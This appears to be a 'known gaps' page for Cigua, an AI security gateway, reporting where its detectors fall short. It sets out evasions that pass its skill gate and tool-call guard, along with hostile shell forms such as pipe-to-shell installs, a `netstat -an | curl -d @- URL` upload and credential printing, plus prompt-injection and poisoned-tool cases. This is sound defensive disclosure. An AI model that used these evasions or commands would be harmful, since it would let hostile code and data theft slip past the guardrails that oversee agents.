# Known gaps

What Cigua does not do yet, or does not do well enough, with the numbers
behind each statement. The [README](../README.md#known-gaps) lists them in
short. Rows named `B<number>` are tracked in the
[backlog](https://github.com/Ayege/Cigua/blob/main/docs/backlog.md), and
`T<number>` in the [threat model](threat-model.md).

## A Helm install has no ML detectors and keeps no decision record

The chart's guard lists only the Coraza + CRS detector, so prompt injection, PII, toxicity, topics and grounding are not detected after `helm install`, while the chart's default profile still asks to redact `CG-DLP-001`, which no deployed detector emits. The console's protection view reports, at medium, the measured detections that have no ready plugin. A block leaves Prometheus counters only (no request id, rule or reason) unless `guard.sink` or the store is set. `GatewayPolicy.spec.requestsPerMinute` is accepted and counted as a control but not enforced; `tokensPerMinute` is enforced.

Tracking: B690, B691, B692

## Prompt injection is below target on one external suite

ml-detectors 0.4.0, with Cigua's own open model, reaches F1 0.91 on deepset-pi and 1.00 on gandalf, but flags 2 of 123 benign prompts on jailbreak-cls (FPR 0.016, target 0.01), so `cigua coverage` shows `below-target`. The model is not published yet: run it with `CIGUA_MODEL_PI3=<model dir>`; without it the plugin is 0.3.0.

Tracking: [Bench](bench.md)

## Non-English prompts

The injection classifiers flag 36% of benign non-English prompts. The opt-in translation pass (`CIGUA_TRANSLATE=1`) cuts that to 4% at the same recall, at about 0.7 s more per flagged prompt on CPU (0.3 s with the CTranslate2 int8 model). A mistranslation can hide an attack.

Tracking: [ADR-0032](adr/0032-translation-pass.md)

## Windowed streaming is opt-in

Text released before a late detection has already reached the client, so profiles that cannot accept this keep the default, buffered mode.

Tracking: [ADR-0031](adr/0031-windowed-streaming-inspection.md)

## The chat-template scan accepts a conversation value as a whole subscript

The pickle scanner follows the text a chat template holds to every place where Jinja reads an attribute by a computed name, with the special tokens its model file declares, and fails closed on text it cannot follow. A subscript or `str.format` by one whole value of the conversation (`x[messages[0].content]`) is still accepted, as published templates do, so a template that takes attribute names from chat messages, one per subscript, is not reported. It takes no account of order or scope, so a genuine template that keeps text and an index under one name can be reported high; none of the 37 published templates it was tried on is reported.

Tracking: [threat T133](threat-model.md)

## The skill check does not tell malicious from harmless skills

On MaliciousSkillBench Cigua catches 43 of 839 malicious skills at the gate and flags 34 of 545 harmless ones; Cisco's skill-scanner with rules only catches 65 and flags 22. An instruction that sounds reasonable and sends the agent to a harmful script or document is not seen. After the fixes every file of a skill is read and what cannot be is listed, and 79 of 2,687 published skills not seen before still fail the gate (2.9%): mostly "do not tell the user" followed by a claim about the product, and installers that are not on the short list of known ones.

On MalSkillBench the check from before the fixes (`c1f8e410`) catches 18% of the generated attacks (17% after them), against 46% to 55% for Cisco's skill-scanner and agent-audit, and 14% of those whose harm is in code: a script that runs what it downloaded or decoded gives no finding.

The fix of B669 reports it: scored once on the held-out half, it catches 28.8% of the generated attacks (17.3% before the fix) and 33% of those whose harm is in code, against 47% to 56% and 58% to 78% for Cisco's skill-scanner and agent-audit, and flags 6.5% of the safe skills; on 1,171 published skills from 40 new repositories it flags 59 (5.0%, 53 of them false alarms, 4 new with the fix: vendored libraries and a `sh -c` of a locally built command) ([report](../bench/reports/2026-12-22-malskillbench-b669.md)).

Code that is built and run, and not fetched or decoded (`shell=True` on a built command, `os.system`, a `chmod 4755` of a system binary), is not reported (B684).

The fix does not follow a download that is unpacked and whose files are run (`curl … | tar xz -C /tmp`, then `/tmp/p/run`), a name made at run time, a value kept in a data structure, `[Diagnostics.Process]::Start($f)`, a `-ArgumentList` inside a splatted hash table, a PowerShell parameter written with a backtick inside, or `"$($f)"`.

A function body, an `if`/`try`/`foreach` block, a `( … )` subshell, a `ForEach-Object { iex $_ }` block, a Windows path (`.\setup.exe`, `C:\Temp\Setup.exe` in any case), `Invoke-RestMethod`, `curl.exe`, `Start-BitsTransfer`, `certutil -urlcache`, `Set-Content`/`Out-File`, `[IO.File]::WriteAllBytes`, `gc $f | iex`, a PowerShell line that ends with a backtick and `os.execv`/`os.spawnl` are read.

Still passing the gate (known gaps of the fourth audit):

- a Python or JavaScript assignment longer than 1,200 bytes does not mark its name (`code = requests.get(U).text + '<1,300 bytes of text>'`, then `exec(code)`; shell and PowerShell assignments are not affected);
- the caps on a statement (64 KB, 500 lines) can put a sink and its value in two statements;
- a copy of a name that holds a downloaded path (`$g = $f`, then `& $g`; `foreach ($x in @($f)) { Start-Process $x }`; a PowerShell function that runs its parameter and is called with the file, `Run-It $f`);
- `Start-Process` with a common-parameter alias before the file (`-ea 0 $f`), the file in brackets (`-FilePath ($f)`) or after `-InformationVariable iv`;
- `[System.Diagnostics.Process]::Start($f)`;
- a `-Command` or `-c` script that names the file through a variable of the script around it (`powershell -Command "& $f"`, `bash -c "$f"`);
- a PowerShell string that ends with a backslash hides the rest of its line (`"C:\Temp\"`);
- cmd spellings (`cmd /c call $f`, the full path of `cmd.exe`, `/c` joined to its command);
- `pwsh -SettingsFile s.json -File $f`;
- a long string of which only the last 128 bytes are read, so an interpreter before them is lost;
- an `[ordered]@{}` splat and brackets nested more than 8 deep;
- `rundll32` and `mshta`;
- a lambda that is given the value later (`run = lambda c: os.system(c)`, then `run(fetched)`; `f = lambda: os.system(v)` and `Thread(target=lambda: os.system(v))` are caught);
- a file with a document extension (html, htm, csv, pdf, txt, json, md, log, xml, png, jpg) that `Start-Process` or `Invoke-Item` opens by its name is not a run, so a downloaded `.html` page with a script in it passes, while a document whose name is kept in a variable (`$doc = "$env:TEMP\guide.pdf"`, then `Start-Process $doc`) is still reported as a run.

A call longer than 4,000 bytes (or with more than 64 arguments) that holds a fetched or decoded value is reported as a run unless its program is a tool that takes no script (`gh issue create --body "<4 KB>" + summary`, `python3 tool.py`) and the call asks for no shell as far as it goes and names no interpreter as `executable=`; a shell command that is built around a value that is only an argument of the command, and a file of a GitHub release page that a document installs and runs, are medium and do not fail the gate.

Tracking: [report](../bench/reports/2026-12-20-malicious-skill-bench.md), [MalSkillBench](../bench/reports/2026-12-20-malskillbench.md), B667, B669

## The opt-in skill judge can send a secret through some links and a plugin's own words

The skill judge (`--judge claude`, ADR-0077) never sends a file that a rule found a secret in, wherever the finding's location is read from, nor a secret finding's message, with the exceptions below. The first three need a plugin that names files through a linked folder, which Cigua's own scanners do not; the fourth needs a plugin with detection ids of its own.

- A location that reads both inside the skill holding a link and through that link (`s1/lnk%2Fnotes.md`, or a location relative to the scanned folder read from a working directory inside that skill) places the finding in the skill with the link, so the other skill's file is sent.
- `..` after a link is cleaned without following the link, by the plugin runtime (`ReportedPath`) and by the placing, so `s1/lnk/../notes.md` is read as a file of `s1`.
- A link inside a folder that the listing skips (`node_modules`) is not known as a link.
- A finding of a detection that is not in the catalog keeps the scanner's message and holds back no file, and a detection id is sent as the scanner wrote it, so a plugin that puts a match in either sends it.

A secret in a file that no rule reports leaves with the skill. The judge has never called the API, so its accuracy and cost are not measured.

Tracking: [threat T297](threat-model.md)

## Tool-description checks know wordings, not intent

On 49 poisoned MCP tool descriptions worded freely by an author who had not seen the rules, Cigua reports 3 and Cisco's rule-based scanner 1. A clean result means no known wording, not a safe tool. A scanner with a model as judge does better; wrapping one with a local model is B266 in the [roadmap](roadmap.md)

Tracking: [report](../bench/reports/2026-12-19-mcp-tool-descriptions.md)

## Model-file scanning raises false alarms and has stated holes

On new files 14 of 58 safe GGUF files and 8 of 245 safe pickles failed the default gate.

After the fixes, on 1,042 other new safe files, 12 fail (1.2%, against an aim of 1%): 9 of 419 pickles and 2 of 150 GGUF files, where picklescan and modelscan flag 3.

After the fixes made since (two PyTorch names, an enum lookup, and code after a joblib array, B666), on a third set of 1,050 new safe files, 13 fail (1.2%): 6 of 442 pickles and 7 of 350 chat templates, where picklescan and modelscan flag 2. Of the 13, 3 are TorchScript archives whose code members were walked as pickles, 3 hold scikit-learn or Keras classes missing from the safe list (both fixed, B681), and 7 are chat templates that look up a key the reader cannot compute, where it fails closed (a lookup in a dict that the template made is read as one of its values since B682; a lookup in a dict that is a value of the conversation, such as a tool's own `$defs`, still fails closed).

A fourth set of 927 new safe files, drawn with a quota for each kind and with the scanner frozen first, measured those fixes: the headline of 37 flagged (4.0%, 2.9 to 5.5) is stratified and is **not the false alarm rate and not comparable with 1.2%**; it holds 6 attacks (proofs of concept), which Cigua flags (31 of 921 without them, 3.4%). Per kind: TorchScript 16 of 20 (80.0%, 58.4 to 91.9), joblib 9 of 94, Keras 6 of 93, templates that look up a table 3 of 35, other templates 1 of 150, GGUF 2 of 150, other pickles 0 of 335, other formats 0 of 50. The `code/` source of TorchScript archives and the three names are fixed (0 of 20 flagged for the source; the round-3 scanner flags 20 of 20, 17 more files in all, exact McNemar p = 0.00002, no new false alarm), but **16 of 20 TorchScript archives failed the gate** for `torch.jit._pickle.restore_type_tag` called with a type string (how `torch.jit.save` writes a typed list), 8 files held other scikit-learn and Keras names that were not on the safe list, and 4 templates that walk a tool's `$ref` schema or look up a table of non-literal strings still fail closed.

Since that round the type string is accepted in the pickles of a TorchScript archive when it parses in a strict grammar of types (B685), and the scikit-learn and Keras classes, and the functions that scikit-learn's own pickles name, are generated lists read from pinned releases (B686, B689): the 24 files of that round that were flagged for these causes are flagged by none now, which is checked on those files and **not yet measured on new ones** (a fifth round, rules in [ROUND-5.md](../hack/eval/model-files/ROUND-5.md)). Still reported: a class with a function parameter (`FunctionTransformer`, `TransformedTargetRegressor`, the scorers), scipy's `BSpline` and names of releases the lists were not made from.

The scan of a TorchScript archive does not check the operators that its source calls.

A `chat_template` that is not valid Jinja, such as Ollama's Go template `{{ .Prompt }}`, is reported high, because the reader cannot tell a block Jinja rejects from one it fails to read: the publisher writes Jinja or leaves the field out.

Also: a class of a third-party package the pickle scanner does not know is reported medium, below the default gate, so such a pickle passes unless the package is on the deny list, the pickle passes the class text that could be a command, or the package lies beside the model; a package an attacker has already put on the machine that loads the model runs when it is imported, and a scan of the model file cannot see that; in a TensorFlow graph only the `WriteFile` (high) and `ReadFile` (medium) operations are looked for, by name, and the rest of the graph is not read (run the modelscan plugin for a fuller check); a backdoor that is ordinary arithmetic in a model graph is not visible to a static scan.

Tracking: [report on new files](../bench/reports/2026-12-20-fresh-model-files.md), [second round](../bench/reports/2026-12-20-fresh-model-files-round-2.md), [third round](../bench/reports/2026-12-21-fresh-model-files-round-3.md), [fourth round](../bench/reports/2026-12-22-fresh-model-files-round-4.md), [outside-files report](../bench/reports/2026-12-19-outside-files.md), B666

## A model file that no scanner reads is listed but does not fail the default gate

A scan lists, as `CG-SC-011` (low), each file of a known model format (`catalog/model-formats.yaml`) that no scanner of the scan reads: Core ML, TensorFlow Lite, TensorRT, ExecuTorch, Caffe, RKNN, a `.bin` or `.ckpt` that is not a pickle (firmware and raw weights use `.bin` too), a pickle in zstd or compress (`.zst`, `.Z`), and a link to a model or to a folder the scan does not reach. The default gate passes it (below `failOn: high`); the strict example profile raises it to medium with `severity` and fails. A scanner is a reader only for the files its plugin declares with `reads` (the reference pickle scanner ships its list); one that declares none reads none. Not listed: files in folders the scanners skip (`.git`, `node_modules`, venvs), a model inside an archive (a `bundle.zip` holding `m.tflite`, an `.npz` holding `inner.mlmodel`: the archive counts as read, its members are not judged by name), any format not in the catalog, and the files of a scan the worker or admission runs on a remote copy. A file the pickle scanner cannot open or read to the end because it is too large, encrypted or nested too deep fails the gate, but a pickle it cannot parse to the end is reported medium, below the default gate.

Tracking: [ADR-0018 amendment](adr/0018-coverage-honesty.md), [threat T296](threat-model.md), [T133](threat-model.md)

## Pipe-to-shell in prompts and tool results

`cigua-code-safety` blocks `curl URL | sh` in replies and tool calls. In a tool result it only reports it (score 0.45, recorded, below the default threshold), and a prompt is not read, so both rest on the Coraza rule set, which misses the plain `curl -s` form. The call that follows a poisoned tool result is blocked either way.

Tracking: [Bench](bench.md#pipe-to-shell-installers-b549)

## Some attack commands in tool calls pass the default profile

The Coraza plugin skips four rule-set rules for tool calls (0.6.0), because they read every shell call as an attack, and `cigua-code-safety` reads a tool call for what they caught: a security tool or the firewall switched off, an account or privilege change, credentials printed or sent, a download or a decoded payload run, a miner. On two lists written for the audits (182 attack and 284 ordinary shell commands, 2026-12-23) the guard blocks 179 attacks and 44 ordinary commands. Still allowed where an agent may use a shell tool without flow control: an argument the shell computes (a loop variable, a substitution), an interpreter's own string, uploads that are the same text as calls to an API (`netstat -an | curl -d @- URL`, a project archive), `zcat FILE | sh`, a secret in a header, a renamed miner, credentials a command prints itself (`kubectl config view --raw`), and a command written to a file and run in a later call. Other rule-set rules still block 29 of the ordinary commands (`cat /etc/group`, `export PATH=...`, `curl -s http://localhost:8080/health`).

Tracking: [bench.md](bench.md#tool-call-command-classes-b643), B644

## The inventory lists only models that are written out

`cigua inventory --path` and `cigua bom` list the models that code, container files, configuration and CI name. On six repositories it had not seen it listed 203 of 522 (39%), missing most a model given as the default of a `model_path`-like name, and took 53 Hugging Face datasets for models ([report](../bench/reports/2026-12-20-models-named-in-code.md), B670, B671). Since then a Hub address given as the default of such a name is listed, and a dataset or a Space is not; that change is not yet measured on new repositories. A name that the code computes or passes on is not listed, and models named only in tests, in prose or in a list of more than 40 are left out; the output counts these files and the AI-BOM states that its completeness is unknown.

Tracking: [inventory](inventory-posture.md#what-the-filesystem-source-does-not-list), B670, B671

## The console and compliance evidence ignore `spec.detectors.source`

With `spec.detectors.source: admitted`, the guard, `cigua coverage`, `cigua plugin verify --profile` and the protection review refuse a detector Cigua does not admit. The console does not: its coverage pages rate every profile as `any`, so an id that only a refused detector checks still shows as covered, and its profile risks leave out the medium finding for each such id. Compliance evidence counts the ids of every configured plugin the index lists as passed, a rejected or candidate plugin and a `+byo` build included.

Tracking: [ADR-0079](adr/0079-bring-your-own-detector.md), [threat T298](threat-model.md)
